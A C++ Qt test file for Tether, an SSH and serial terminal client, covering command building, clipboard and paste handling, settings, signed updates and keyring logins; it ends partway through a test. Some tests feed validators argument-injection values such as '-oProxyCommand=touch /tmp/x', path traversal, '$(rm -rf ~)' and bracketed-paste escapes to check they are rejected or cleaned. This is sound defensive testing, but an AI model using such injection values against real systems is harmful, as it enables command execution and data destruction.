#include <QDir>
#include <QFile>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QRandomGenerator>
#include <QStandardPaths>
#include <QScopeGuard>
#include <QProcess>
#include <QElapsedTimer>
#include <QClipboard>
#include <QQuickWindow>
#include <QGuiApplication>
#include <QInputMethodEvent>
#include <QSignalSpy>
#include <QTcpServer>
#include <QTcpSocket>
#include <QTemporaryDir>
#include <QtTest>

#include <memory>

#include "assistant.h"
#include "backend.h"
#include "sftp.h"
#include "terminalview.h"
#ifdef TETHER_LIBSSH
#include "sshsession.h"
#endif
#include "updater.h"
#include "serialports.h"
#include "theme.h"
#include "translator.h"

// A web server on this computer for the update tests: each path answers
// with the bytes it was given, anything else with 404.
struct WebServer {
    QTcpServer server;
    QHash<QString, QByteArray> files;
    QStringList asked;

    WebServer()
    {
        server.listen(QHostAddress::LocalHost);
        QObject::connect(&server, &QTcpServer::newConnection, &server, [this] {
            while (QTcpSocket *socket = server.nextPendingConnection()) {
                QObject::connect(socket, &QTcpSocket::disconnected, socket, &QObject::deleteLater);
                QObject::connect(socket, &QTcpSocket::readyRead, socket, [this, socket] {
                    if (!socket->peek(64 * 1024).contains("\r\n\r\n"))
                        return;
                    const QString path = QString::fromLatin1(socket->readAll()).section(' ', 1, 1);
                    asked << path;
                    const bool found = files.contains(path);
                    const QByteArray body = files.value(path);
                    socket->write((found ? "HTTP/1.1 200 OK" : "HTTP/1.1 404 Not Found")
                                  + QByteArray("\r\nConnection: close\r\nContent-Length: ")
                                  + QByteArray::number(body.size()) + "\r\n\r\n" + body);
                    socket->disconnectFromHost();
                });
            }
        });
    }
    QString url() const { return QString("http://127.0.0.1:%1").arg(server.serverPort()); }
};

// A release as the publishing workflow makes it, signed with a key made for
// the test: latest.json, its signature, and the package it lists.
struct SignedRelease {
    QTemporaryDir dir;
    QString publicKey;       // the base64 part, as built into Tether
    QByteArray package = QByteArray("the package").repeated(5000);
    QString name;

    bool makeKey()
    {
        const QString keygen = QStandardPaths::findExecutable("ssh-keygen");
        if (keygen.isEmpty() || QProcess::execute(keygen, {"-q", "-t", "ed25519", "-N", "", "-f", dir.filePath("key")}) != 0)
            return false;
        QFile pub(dir.filePath("key.pub"));
        if (!pub.open(QIODevice::ReadOnly))
            return false;
        publicKey = QString::fromLatin1(pub.readAll()).section(' ', 1, 1);
        return !publicKey.isEmpty();
    }
    QByteArray manifest(const QString &version, const QJsonObject &changes = {}) const
    {
        QJsonObject asset{{"name", name.isEmpty() ? QString("tether-%1-1-x86_64.pkg.tar.zst").arg(version) : name},
                          {"size", package.size()},
                          {"sha256", QString::fromLatin1(QCryptographicHash::hash(package, QCryptographicHash::Sha256).toHex())}};
        for (auto it = changes.begin(); it != changes.end(); ++it) {
            if (it.value().isNull())
                asset.remove(it.key());
            else
                asset[it.key()] = it.value();
        }
        return QJsonDocument(QJsonObject{{"version", version}, {"assets", QJsonArray{asset}}}).toJson();
    }
    QByteArray sign(const QByteArray &bytes, const QString &key = {}) const
    {
        const QString path = dir.filePath("signed");
        QFile::remove(path + ".sig");
        QFile file(path);
        if (!file.open(QIODevice::WriteOnly))
            return {};
        file.write(bytes);
        file.close();
        QProcess keygen;
        keygen.start("ssh-keygen", {"-Y", "sign", "-f", key.isEmpty() ? dir.filePath("key") : key, "-n", "tether-update", path});
        keygen.waitForFinished(20000);
        QFile signature(path + ".sig");
        return signature.open(QIODevice::ReadOnly) ? signature.readAll() : QByteArray();
    }
    // What GitHub's API answers for the newest release, its files on web.
    void publish(WebServer &web, const QString &version, const QByteArray &list, const QByteArray &signature,
                 const QByteArray &file) const
    {
        const QString pkg = name.isEmpty() ? QString("tether-%1-1-x86_64.pkg.tar.zst").arg(version) : name;
        QJsonArray assets;
        auto add = [&](const QString &asset, const QByteArray &bytes) {
            if (bytes.isNull())
                return;
            const QString path = "/assets/" + asset;
            web.files[path] = bytes;
            assets << QJsonObject{{"name", asset}, {"size", bytes.size()}, {"url", web.url() + path},
                                  {"browser_download_url", web.url() + path}};
        };
        add("SHA256SUMS", "unused here");
        add("latest.json", list);
        add("latest.json.sig", signature);
        add(pkg, file);
        web.files["/repos/oren1031/tether/releases/latest"] = QJsonDocument(QJsonObject{
            {"tag_name", "v" + version}, {"body", "Notes"}, {"html_url", "https://example.com/release"},
            {"assets", assets}}).toJson();
    }
    // A Tether older than the release, asking this web server as if it were GitHub.
    void pointAt(Updater &updater, const WebServer &web) const
    {
        updater.setPublicKey(publicKey);
        updater.setApiBase(web.url() + "/");
        updater.setInstallKind("pacman");
        updater.setDownloadDirectory(dir.filePath("updates"));
    }
};

class TetherTests : public QObject {
    Q_OBJECT

    // Runs a check for updates to its end and gives what Tether would say.
    static QString checkedMessage(Updater &updater)
    {
        updater.check(false);
        if (!QTest::qWaitFor([&] { return updater.state() != "checking"; }, 30000))
            return "the check never finished";
        return updater.message();
    }

private slots:
    void sshCommandUsesEveryField()
    {
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "/usr/bin/ssh");
        backend.setSetting("shareConnections", false);
        const QVariantMap launch = backend.launch({
            {"kind", "ssh"}, {"name", "Pi"}, {"host", "example.com"}, {"user", "pi"}, {"port", 2222}, {"reconnect", false},
            {"identityFile", "~/.ssh/id_ed25519"}, {"jumpHost", "me@bastion"},
            {"options", "ServerAliveInterval 30\n\nCompression=yes"},
            {"forwards", QVariantList{QVariantMap{{"type", "L"}, {"spec", "8080:localhost:80"}},
                                      QVariantMap{{"type", "D"}, {"spec", "1080"}}}}});
        QVERIFY2(!launch.contains("error"), qPrintable(launch.value("error").toString()));
        QCOMPARE(launch["program"].toString(), QString("/usr/bin/ssh"));
        QCOMPARE(launch["args"].toStringList(),
                 QStringList({"-p", "2222", "-l", "pi", "-i", QDir::homePath() + "/.ssh/id_ed25519",
                              "-J", "me@bastion", "-L", "8080:localhost:80", "-D", "1080",
                              "-o", "ServerAliveInterval=30", "-o", "Compression=yes", "--", "example.com"}));
        QCOMPARE(launch["title"].toString(), QString("Pi"));
        QVERIFY(launch["splittable"].toBool());
    }

    void fieldsCantBecomeSshOptions()
    {
        auto error = [](const QVariantMap &extra) {
            QVariantMap p{{"kind", "ssh"}, {"name", "x"}, {"host", "example.com"}};
            p.insert(extra);
            return Backend::validate(p);
        };
        QVERIFY(error({}).isEmpty());
        QVERIFY(!error({{"host", "-oProxyCommand=touch /tmp/x"}}).isEmpty());
        QVERIFY(!error({{"host", "a b"}}).isEmpty());
        QVERIFY(!error({{"user", "-F/etc/passwd"}}).isEmpty());
        QVERIFY(!error({{"jumpHost", "-oProxyCommand=x"}}).isEmpty());
        QVERIFY(!error({{"port", 70000}}).isEmpty());
        QVERIFY(!error({{"options", "-oProxyCommand=x"}}).isEmpty());
        QVERIFY(!error({{"options", "=nokey"}}).isEmpty());
        QVERIFY(!error({{"forwards", QVariantList{QVariantMap{{"type", "L"}, {"spec", "-oX"}}}}}).isEmpty());
        QVERIFY(!error({{"forwards", QVariantList{QVariantMap{{"type", "X"}, {"spec", "80"}}}}}).isEmpty());
        QVERIFY(error({{"forwards", QVariantList{QVariantMap{{"type", "R"}, {"spec", "*:9000:[::1]:22"}}}}}).isEmpty());
        QVERIFY(error({{"host", "fe80::1%eth0"}}).isEmpty());
    }

    void serialCommandAndChecks()
    {
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("picocom", "/usr/bin/picocom");

        // A file the test can open stands in for the device; validation only
        // takes /dev paths, so check the command through quickConnect-free launch.
        QVariantMap p{{"kind", "serial"}, {"name", "Board"}, {"device", "/dev/null"}, {"baud", 9600},
                      {"dataBits", 7}, {"parity", "even"}, {"stopBits", 2}, {"flow", "hardware"},
                      {"enter", "crlf"}, {"echo", true}};
        const QVariantMap launch = backend.launch(p);
        QVERIFY2(!launch.contains("error"), qPrintable(launch.value("error").toString()));
        QCOMPARE(launch["args"].toStringList(),
                 QStringList({"--baud", "9600", "--databits", "7", "--parity", "e", "--stopbits", "2",
                              "--flow", "h", "--omap", "crcrlf", "--echo", "/dev/null"}));
        QVERIFY(!launch["splittable"].toBool());

        p["device"] = "/dev/ttyDoesNotExist9";
        QVERIFY(backend.launch(p).value("error").toString().contains("not connected"));
        p["device"] = "/dev/../etc/passwd";
        QVERIFY(!Backend::validate(p).isEmpty());
        p["device"] = "/dev/null";
        p["baud"] = 0;
        QVERIFY(!Backend::validate(p).isEmpty());

        backend.setTool("picocom", "");
        p["baud"] = 9600;
        QVERIFY(backend.launch(p).value("error").toString().contains("picocom"));
    }

    void terminalIsATextFieldToTouchKeyboards()
    {
        TerminalView view;
        view.setSize(QSizeF(800, 400));
        // Qt for Android drops everything an on-screen keyboard sends as text
        // (every letter) unless the focused item has a property with this
        // name, as Qt's own text fields do.
        QVERIFY(view.property("inputMethodHints").isValid());
        QInputMethodQueryEvent query(Qt::ImHints | Qt::ImEnterKeyType | Qt::ImSurroundingText | Qt::ImCursorPosition);
        QCoreApplication::sendEvent(&view, &query);
        const auto hints = Qt::InputMethodHints(query.value(Qt::ImHints).toInt());
        QVERIFY(hints.testFlag(Qt::ImhNoPredictiveText));
        QVERIFY(!hints.testFlag(Qt::ImhHiddenText));
        QCOMPARE(view.property("inputMethodHints").toInt(), int(hints));
        // A Return key: "Done", the default, closes the keyboard after every command.
        QCOMPARE(query.value(Qt::ImEnterKeyType).toInt(), int(Qt::EnterKeyReturn));
        // Something to delete before the cursor, for keyboards that delete that way.
        const QString around = query.value(Qt::ImSurroundingText).toString();
        QVERIFY(!around.isEmpty());
        QCOMPARE(query.value(Qt::ImCursorPosition).toInt(), int(around.size()));

#ifndef Q_OS_WIN
        // Such a keyboard removing the character before the cursor is a Backspace.
        QSignalSpy done(&view, &TerminalView::finished);
        QVERIFY(view.start("/bin/sh", {"-c", "stty -echo; read a; echo \"got:$a\""}));
        QTest::qWait(300);
        auto commit = [&](const QString &text, int from = 0, int length = 0) {
            QInputMethodEvent event;
            event.setCommitString(text, from, length);
            QCoreApplication::sendEvent(&view, &event);
        };
        commit("l"); commit("s"); commit("x"); commit("y");
        commit({}, -1, 1);       // one character back
        commit({}, -1, 1);
        commit(" "); commit("-"); commit("l");
        commit("\n");
        QVERIFY(done.wait(5000));
        QVERIFY2(view.screenText(10).contains("got:ls -l"), qPrintable(view.screenText(10)));
#endif
    }

    void touchKeyboardTextReachesTheProgram()
    {
#ifndef Q_OS_WIN
        // Gboard's way: a word grows as composing text, gets corrected, and is
        // committed later; then Enter. Each letter must reach the program.
        TerminalView view;
        view.setSize(QSizeF(800, 400));
        QSignalSpy done(&view, &TerminalView::finished);
        QVERIFY(view.start("/bin/sh", {"-c", "stty -echo; read a; echo \"got:$a\""}));
        QTest::qWait(300);
        auto compose = [&](const QString &preedit, const QString &commit = {}) {
            QInputMethodEvent event(preedit, {});
            if (!commit.isNull())
                event.setCommitString(commit);
            QCoreApplication::sendEvent(&view, &event);
        };
        compose("y");
        compose("ye");
        compose("yes");
        compose("yez");          // the keyboard changes its mind
        compose("yes");
        compose("", "yes");      // committed, nothing more to type
        compose("x");            // a new word, then deleted by the keyboard
        compose("");
        view.sendKey("enter");
        QVERIFY(done.wait(5000));
        QVERIFY2(view.screenText(10).contains("got:yes"), qPrintable(view.screenText(10)));
#endif
    }

    // OSC 52: Claude Code and vim on a server copy by asking the terminal.
    void programsCopyButNeverReadTheClipboard()
    {
        QClipboard *clipboard = QGuiApplication::clipboard();
        QQuickWindow window;
        window.resize(640, 300);
        TerminalView view(window.contentItem());
        view.setSize(QSizeF(640, 300));
        window.show();
        window.requestActivate();
        QVERIFY(QTest::qWaitForWindowActive(&window));
        view.forceActiveFocus();
        auto copy = [](const QByteArray &text, const QByteArray &which = "c") {
            return QByteArray("\x1b]52;" + which + ";" + text.toBase64() + "\x07");
        };

        clipboard->setText("before");
        const QString text = QString::fromUtf8("one\n\ttwo é שלום");
        view.feed(copy(text.toUtf8()));
        QCOMPARE(clipboard->text(), text);
        // The other ending, and no clipboard named.
        view.feed("\x1b]52;;" + QByteArray("plain").toBase64() + "\x1b\\");
        QCOMPARE(clipboard->text(), QString("plain"));

        // The network may cut it anywhere: every length of padding, at every place.
        for (const QByteArray &word : {QByteArray("a"), QByteArray("ab"), QByteArray("abc"), QByteArray("abcd")}) {
            const QByteArray whole = copy(word);
            for (int cut = 1; cut < whole.size(); ++cut) {
                clipboard->setText("before");
                view.feed(whole.left(cut));
                view.feed(whole.mid(cut));
                QVERIFY2(clipboard->text() == QString::fromUtf8(word), qPrintable(QString("%1 cut at %2").arg(QString(word)).arg(cut)));
            }
        }
        const QByteArray large = QByteArray("0123456789abcde\n").repeated(6000);
        const QByteArray sent = copy(large);
        for (qsizetype at = 0; at < sent.size(); at += 4093)
            view.feed(sent.mid(at, 4093));
        QCOMPARE(clipboard->text(), QString(large));

        // Control characters are dropped.
        view.feed(copy("ls\x1b[201~\x07 x"));
        QCOMPARE(clipboard->text(), QString("ls[201~ x"));

        // Nothing, nonsense, or far too much leaves the clipboard alone.
        clipboard->setText("mine");
        view.feed("\x1b]52;c;\x07");
        view.feed("\x1b]52;c;!!!!\x07");
        view.feed(copy(QByteArray(1024 * 1024 + 1, 'x')));
        QCOMPARE(clipboard->text(), QString("mine"));

        // A program that asks what is on it gets no answer.
        const QByteArray asked = view.repliesTo("\x1b]52;c;?\x07");
        QVERIFY2(asked.isEmpty(), asked.toHex());
        QVERIFY(!view.repliesTo("\x1b[c").isEmpty()); // the check itself works
        QCOMPARE(clipboard->text(), QString("mine"));

        // Nor may a terminal that isn't the one being used copy.
        view.setFocus(false);
        QVERIFY(!view.hasActiveFocus());
        view.feed(copy("background"));
        QCOMPARE(clipboard->text(), QString("mine"));
        view.forceActiveFocus();
        view.feed(copy("again"));
        QCOMPARE(clipboard->text(), QString("again"));
    }

    void pastedTextIsCleanedAndSeveralLinesAreAskedAbout()
    {
        // Escape and the other control characters never reach the program:
        // text copied from a web page can't close the bracketed paste early
        // (ESC [ 201 ~) or send the terminal commands. Tab and Enter stay.
        QCOMPARE(TerminalView::cleanPaste(QString::fromUtf8("ls\x1b[201~\nrm -rf ~\r\n\tdone\x07\x7f\xc2\x9b" "31m é")),
                 QString::fromUtf8("ls[201~\rrm -rf ~\r\tdone31m é"));
#ifndef Q_OS_WIN
        QClipboard *clipboard = QGuiApplication::clipboard();
        TerminalView view;
        view.setSize(QSizeF(800, 400));
        QSignalSpy question(&view, &TerminalView::pasteQuestion);
        QVERIFY(view.start("/bin/sh", {"-c", "stty -echo; while read line; do echo \"got:$line\"; done"}));
        QTest::qWait(300);
        // One line without Enter: typed as it is, to be looked at.
        clipboard->setText("echo one");
        view.pasteClipboard();
        QCOMPARE(question.count(), 0);
        view.sendKey("enter");
        QTRY_VERIFY2_WITH_TIMEOUT(view.screenText(10).contains("got:echo one"), qPrintable(view.screenText(10)), 5000);
        // Several lines would each run as they land: asked first, nothing sent.
        clipboard->setText("first\nsecond\x1b[201~\n");
        view.pasteClipboard();
        QCOMPARE(question.count(), 1);
        QCOMPARE(question.first().at(0).toString(), QString("first\rsecond[201~\r"));
        QCOMPARE(question.first().at(1).toInt(), 2);
        QTest::qWait(300);
        QVERIFY(!view.screenText(10).contains("got:first"));
        // The answer is yes.
        view.paste(question.first().at(0).toString());
        QTRY_VERIFY2_WITH_TIMEOUT(view.screenText(10).contains("got:second[201~"), qPrintable(view.screenText(10)), 5000);
        QVERIFY(view.screenText(10).contains("got:first"));
        // A program that asked for bracketed paste shows the lines itself.
        view.feed("\x1b[?2004h");
        clipboard->setText("third\nfourth");
        view.pasteClipboard();
        QCOMPARE(question.count(), 1);
        view.feed("\x1b[?2004l");
        // A touch keyboard's own clipboard pastes by committing the text
        // whole: several lines at once are a paste too, asked about and
        // cleaned; a word and its Enter are still just typing.
        auto commit = [&](const QString &text) {
            QInputMethodEvent event;
            event.setCommitString(text);
            QCoreApplication::sendEvent(&view, &event);
        };
        view.sendKey("enter"); // ends the line the last paste left open
        commit(QString::fromUtf8("seventh\neighth\x1b[201~\n"));
        QCOMPARE(question.count(), 2);
        QCOMPARE(question.last().at(0).toString(), QString("seventh\reighth[201~\r"));
        QTest::qWait(300);
        QVERIFY(!view.screenText(10).contains("got:seventh"));
        commit(QString::fromUtf8("typed\x1b\n"));
        QCOMPARE(question.count(), 2);
        QTRY_VERIFY2_WITH_TIMEOUT(view.screenText(10).contains("got:typed"), qPrintable(view.screenText(10)), 5000);
        // And the question can be turned off in Settings.
        view.setConfirmPaste(false);
        clipboard->setText("fifth\nsixth\n");
        view.pasteClipboard();
        QCOMPARE(question.count(), 2);
        QTRY_VERIFY2_WITH_TIMEOUT(view.screenText(10).contains("got:sixth"), qPrintable(view.screenText(10)), 5000);
#endif
    }

    void loggedSessionsGetALogFile()
    {
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "/usr/bin/ssh");
        backend.setSetting("shareConnections", false);
        const QVariantMap launch = backend.launch({{"kind", "ssh"}, {"name", "My box/1"}, {"host", "box"}, {"reconnect", false},
                                                   {"options", "RemoteCommand=echo 'hi'"}, {"log", true}});
        QVERIFY2(!launch.contains("error"), qPrintable(launch.value("error").toString()));
        // The terminal writes the log itself, so the command is plain ssh.
        QCOMPARE(launch["program"].toString(), QString("/usr/bin/ssh"));
        QCOMPARE(launch["args"].toStringList(), QStringList({"-o", "RemoteCommand=echo 'hi'", "--", "box"}));
        QVERIFY(launch["logPath"].toString().startsWith(dir.filePath("logs") + "/My_box_1-"));
        QVERIFY(QFileInfo(dir.filePath("logs")).isDir());

        // The terminal appends what it prints to that file.
        TerminalView view;
        view.setLogFile(launch["logPath"].toString());
        QSignalSpy done(&view, &TerminalView::finished);
#ifndef Q_OS_WIN
        QVERIFY(view.start("/bin/sh", {"-c", "echo logged-line"}));
        QVERIFY(done.wait(5000));
        QFile log(launch["logPath"].toString());
        QVERIFY(log.open(QIODevice::ReadOnly));
        QVERIFY(log.readAll().contains("logged-line"));
#endif
    }

    void shellQuoting()
    {
        QCOMPARE(Backend::shellQuote("plain-1.2:3"), QString("plain-1.2:3"));
        QCOMPARE(Backend::shellQuote("a b"), QString("'a b'"));
        QCOMPARE(Backend::shellQuote("it's"), QString("'it'\\''s'"));
        QCOMPARE(Backend::shellQuote("$(rm -rf ~)"), QString("'$(rm -rf ~)'"));
        QCOMPARE(Backend::shellQuote(""), QString("''"));
    }

    void quickConnectParses()
    {
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        QVariantMap p = backend.quickConnect("pi@10.0.0.2:2222");
        QCOMPARE(p["user"].toString(), QString("pi"));
        QCOMPARE(p["host"].toString(), QString("10.0.0.2"));
        QCOMPARE(p["port"].toInt(), 2222);
        p = backend.quickConnect("/dev/ttyUSB0 9600");
        QCOMPARE(p["kind"].toString(), QString("serial"));
        QCOMPARE(p["baud"].toInt(), 9600);
        QVERIFY(backend.quickConnect("-oProxyCommand=x").contains("error"));
        QVERIFY(backend.quickConnect("host:notaport").contains("error"));
        QCOMPARE(backend.quickConnect("fe80::1").value("host").toString(), QString("fe80::1"));
    }

    void profilesAndSnippetsPersist()
    {
        QTemporaryDir dir;
        const QString file = dir.filePath("conf/tether.json");
        {
            Backend backend(file, dir.filePath("ssh_config"), dir.filePath("logs"));
            QVERIFY(backend.saveProfile({{"kind", "ssh"}, {"name", "Web"}, {"host", "web.example"},
                                         {"password", "never stored"}}).isEmpty());
            QVERIFY(!backend.saveProfile({{"kind", "ssh"}, {"name", "Bad"}, {"host", "-x"}}).isEmpty());
            QVERIFY(backend.saveSnippet({{"name", "Uptime"}, {"text", "uptime"}, {"run", true}}).isEmpty());
            backend.setFontSize(15);
            QCOMPARE(backend.profiles().size(), 1);

            // Saving an existing id replaces it.
            QVariantMap web = backend.profiles().first().toMap();
            web["name"] = "Web 2";
            QVERIFY(backend.saveProfile(web).isEmpty());
            QCOMPARE(backend.profiles().size(), 1);
        }
        QCOMPARE(QFile::permissions(file) & 0x0077, QFileDevice::Permissions());
        QFile raw(file);
        QVERIFY(raw.open(QIODevice::ReadOnly));
        QVERIFY(!raw.readAll().contains("never stored"));

        Backend reloaded(file, dir.filePath("ssh_config"), dir.filePath("logs"));
        QCOMPARE(reloaded.profiles().size(), 1);
        QCOMPARE(reloaded.profiles().first().toMap()["name"].toString(), QString("Web 2"));
        QCOMPARE(reloaded.snippets().size(), 1);
        QCOMPARE(reloaded.fontSize(), 15);
        QVERIFY(reloaded.removeProfile(reloaded.profiles().first().toMap()["id"].toString()).isEmpty());
        QCOMPARE(reloaded.profiles().size(), 0);
    }

    void settingsPersistAndAreChecked()
    {
        QTemporaryDir dir;
        const QString file = dir.filePath("tether.json");
        {
            Backend backend(file, dir.filePath("ssh_config"), dir.filePath("logs"));
            QCOMPARE(backend.settings().value("accent").toString(), QString("blue"));
            QSignalSpy changed(&backend, &Backend::settingsChanged);
            QVERIFY(backend.setSetting("accent", "green").isEmpty());
            QVERIFY(backend.setSetting("interfaceFontSize", 99).isEmpty());
            QVERIFY(backend.setSetting("blinkingCursor", true).isEmpty());
            QCOMPARE(changed.count(), 3);
            // Setting a value it already has changes nothing.
            QVERIFY(backend.setSetting("accent", "green").isEmpty());
            QCOMPARE(changed.count(), 3);
            QVERIFY(!backend.setSetting("nonsense", 1).isEmpty());
            QVERIFY(!backend.setSetting("lineSpacing", "wide").isEmpty());
            QVERIFY(!backend.setSetting("shell", dir.filePath("no-such-shell")).isEmpty());
            QCOMPARE(backend.settings().value("interfaceFontSize").toInt(), 18);
        }
        QFile raw(file);
        QVERIFY(raw.open(QIODevice::ReadOnly));
        const QJsonObject stored = QJsonDocument::fromJson(raw.readAll()).object().value("settings").toObject();
        // Only what differs from the defaults is written.
        QCOMPARE(stored.keys(), QStringList({"accent", "blinkingCursor", "interfaceFontSize"}));

        Backend reloaded(file, dir.filePath("ssh_config"), dir.filePath("logs"));
        QCOMPARE(reloaded.settings().value("accent").toString(), QString("green"));
        QCOMPARE(reloaded.settings().value("blinkingCursor").toBool(), true);
        QVERIFY(reloaded.resetSettings().isEmpty());
        QCOMPARE(reloaded.settings(), Backend::defaultSettings());
    }

    void localShellSetting()
    {
        QTemporaryDir dir;
        const QString shell = dir.filePath("myshell");
        write(shell, "#!/bin/sh\n");
        QFile::setPermissions(shell, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        QVERIFY(backend.setSetting("shell", shell).isEmpty());
        QCOMPARE(backend.launch({{"kind", "local"}}).value("program").toString(), shell);
    }

    void builtinSchemeColors()
    {
        QTemporaryDir dir;
        Theme theme(dir.filePath("no-omarchy"));
        QVERIFY(!theme.hasOmarchy());
        QVERIFY(theme.builtinSchemes().contains("Solarized Dark"));
        const QVariantMap solarized = theme.schemeColors("Solarized Dark");
        QCOMPARE(solarized.value("background").toString(), QString("#002b36"));
        QCOMPARE(solarized.value("palette").toList().size(), 16);
        QCOMPARE(solarized.value("preview").toList().first().toString(), QString("#dc322f"));
        QVERIFY(theme.schemeColors("Missing").isEmpty());
        // Without Omarchy, "omarchy" is Tether Dark.
        QCOMPARE(theme.schemeColors("omarchy").value("background"), theme.schemeColors("Tether Dark").value("background"));
    }

    void unreadableFileIsKept()
    {
        QTemporaryDir dir;
        const QString file = dir.filePath("tether.json");
        write(file, "{ not json");
        Backend backend(file, dir.filePath("ssh_config"), dir.filePath("logs"));
        QVERIFY(!backend.loadError().isEmpty());
        QVERIFY(!QFile::exists(file));
        QCOMPARE(QDir(dir.path()).entryList({"tether.json.unreadable-*"}).size(), 1);
    }

    void droppedConnectionsReconnectAndTmuxKeepsTheShell()
    {
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "/usr/bin/ssh");
        const QVariantMap launch = backend.launch({{"kind", "ssh"}, {"name", "Web 01"}, {"host", "web"},
                                                   {"persistent", true}});
        QVERIFY2(!launch.contains("error"), qPrintable(launch.value("error").toString()));
        // The pane reconnects when ssh exits with 255; the command is plain ssh.
        QCOMPARE(launch["program"].toString(), QString("/usr/bin/ssh"));
        QVERIFY(launch["reconnect"].toBool());
        const QStringList args = launch["args"].toStringList();
        QCOMPARE(args.first(), QString("-t"));
        QVERIFY(args.contains("ServerAliveInterval=15"));
        QVERIFY(args.contains("ControlMaster=auto"));
        QCOMPARE(args.mid(args.size() - 3, 2), QStringList({"--", "web"}));
        QVERIFY(args.last().startsWith("tmux new-session -A -s tether-web-01 "));
        QVERIFY(!backend.launch({{"kind", "ssh"}, {"name", "x"}, {"host", "web"}, {"reconnect", false}})["reconnect"].toBool());

        // A split gets its own tmux session.
        const QVariantMap split = backend.launch({{"kind", "ssh"}, {"name", "Web 01"}, {"host", "web"},
                                                  {"persistent", true}, {"tmuxSession", "Web 01 2"}});
        QVERIFY(split["args"].toStringList().last().contains("tether-web-01-2"));
        QCOMPARE(Backend::tmuxSessionName("  "), QString("tether-session"));
    }

    void moshCarriesTheSshOptions()
    {
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "/usr/bin/ssh");
        backend.setTool("mosh", "/usr/bin/mosh");
        const QVariantMap launch = backend.launch({{"kind", "ssh"}, {"name", "Pi"}, {"host", "pi"}, {"user", "me"},
                                                   {"port", 2200}, {"transport", "mosh"}});
        QVERIFY2(!launch.contains("error"), qPrintable(launch.value("error").toString()));
        QCOMPARE(launch["program"].toString(), QString("/usr/bin/mosh"));
        const QStringList args = launch["args"].toStringList();
        QVERIFY(args[0].startsWith("--ssh=/usr/bin/ssh -p 2200 -l me"));
        QVERIFY(!args[0].contains("ControlMaster"));
        QCOMPARE(args.mid(1), QStringList({"--", "me@pi"}));
        QVERIFY(!Backend::validate({{"kind", "ssh"}, {"name", "x"}, {"host", "pi"}, {"transport", "mosh"},
                                    {"forwards", QVariantList{QVariantMap{{"type", "D"}, {"spec", "1080"}}}}}).isEmpty());
        QVERIFY(!Backend::validate({{"kind", "ssh"}, {"name", "x"}, {"host", "pi"}, {"transport", "telnet"}}).isEmpty());
    }

    void snippetPlaceholders()
    {
        QCOMPARE(Backend::snippetVariables("git checkout {{branch}} && echo {{ branch }} {{host}} {{env}}"),
                 QStringList({"branch", "env"}));
        QCOMPARE(Backend::snippetPayload({{"text", "deploy {{branch}} to {{host}} {{missing}}"}},
                                         {{"branch", "main"}, {"host", "web"}}),
                 QString("deploy main to web {{missing}}"));
        QVERIFY(Backend::snippetPayload({{"text", "{{date}}"}}).contains('-'));
    }

    void vaultLoginsFillHostsAndKeepPasswordsInTheKeyring()
    {
        QTemporaryDir dir;
        // A stand-in for secret-tool that records what it was asked.
        const QString fake = dir.filePath("secret-tool");
        QFile script(fake);
        QVERIFY(script.open(QIODevice::WriteOnly));
        script.write(QString("#!/bin/sh\necho \"$@\" >> '%1'\ncat >> '%1'\necho >> '%1'\n").arg(dir.filePath("calls")).toUtf8());
        script.close();
        QFile::setPermissions(fake, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);

        const QString file = dir.filePath("tether.json");
        Backend backend(file, dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "/usr/bin/ssh");
        backend.setTool("env", "/usr/bin/env");
        backend.setTool("secret-tool", fake);
        QVERIFY(!backend.saveIdentity({{"name", ""}}, {}).isEmpty());
        // The keyring is asked in the background; identitySaved says how it went.
        QSignalSpy saved_(&backend, &Backend::identitySaved);
        QCOMPARE(backend.saveIdentity({{"name", "Deploy"}, {"user", "deploy"}, {"identityFile", "~/.ssh/deploy"}}, "hunter2"),
                 QString());
        QVERIFY(backend.identities().isEmpty());
        // One at a time: a second save waits for the first.
        QVERIFY(!backend.saveIdentity({{"name", "Other"}}, "x").isEmpty());
        QVERIFY(saved_.wait(5000));
        QCOMPARE(saved_.first().first().toString(), QString());
        const QVariantMap login = backend.identities().value(0).toMap();
        QVERIFY(login["hasPassword"].toBool());
        // A login without a password is answered the same way, a moment later.
        QCOMPARE(backend.saveIdentity({{"name", "Plain"}, {"user", "me"}}, {}), QString());
        QVERIFY(saved_.wait(5000));
        QCOMPARE(backend.identities().size(), 2);
        QCOMPARE(backend.removeIdentity(backend.identities().value(1).toMap()["id"].toString()), QString());

        QFile calls(dir.filePath("calls"));
        QVERIFY(calls.open(QIODevice::ReadOnly));
        const QString recorded = QString::fromUtf8(calls.readAll());
        QVERIFY(recorded.contains("store --label=Tether: Deploy service tether identity " + login["id"].toString()));
        QVERIFY(recorded.contains("hunter2"));

        // The password is nowhere in Tether's own file.
        QFile saved(file);
        QVERIFY(saved.open(QIODevice::ReadOnly));
        QVERIFY(!saved.readAll().contains("hunter2"));

        const QVariantMap launch = backend.launch({{"kind", "ssh"}, {"name", "Web"}, {"host", "web"},
                                                   {"identityId", login["id"]}, {"reconnect", false}});
        const QStringList args = launch["args"].toStringList();
        const QStringList env = launch["environment"].toStringList();
        QCOMPARE(launch["program"].toString(), QString("/usr/bin/ssh"));
        QVERIFY(env.contains("SSH_ASKPASS_REQUIRE=force"));
        QVERIFY(env.contains("TETHER_IDENTITY=" + login["id"].toString()));
        QVERIFY(args.contains("deploy"));
        QVERIFY(args.contains(QDir::homePath() + "/.ssh/deploy"));
        QVERIFY(!(args + env).join(' ').contains("hunter2"));

        QCOMPARE(backend.removeIdentity(login["id"].toString()), QString());
        QVERIFY(backend.identities().isEmpty());
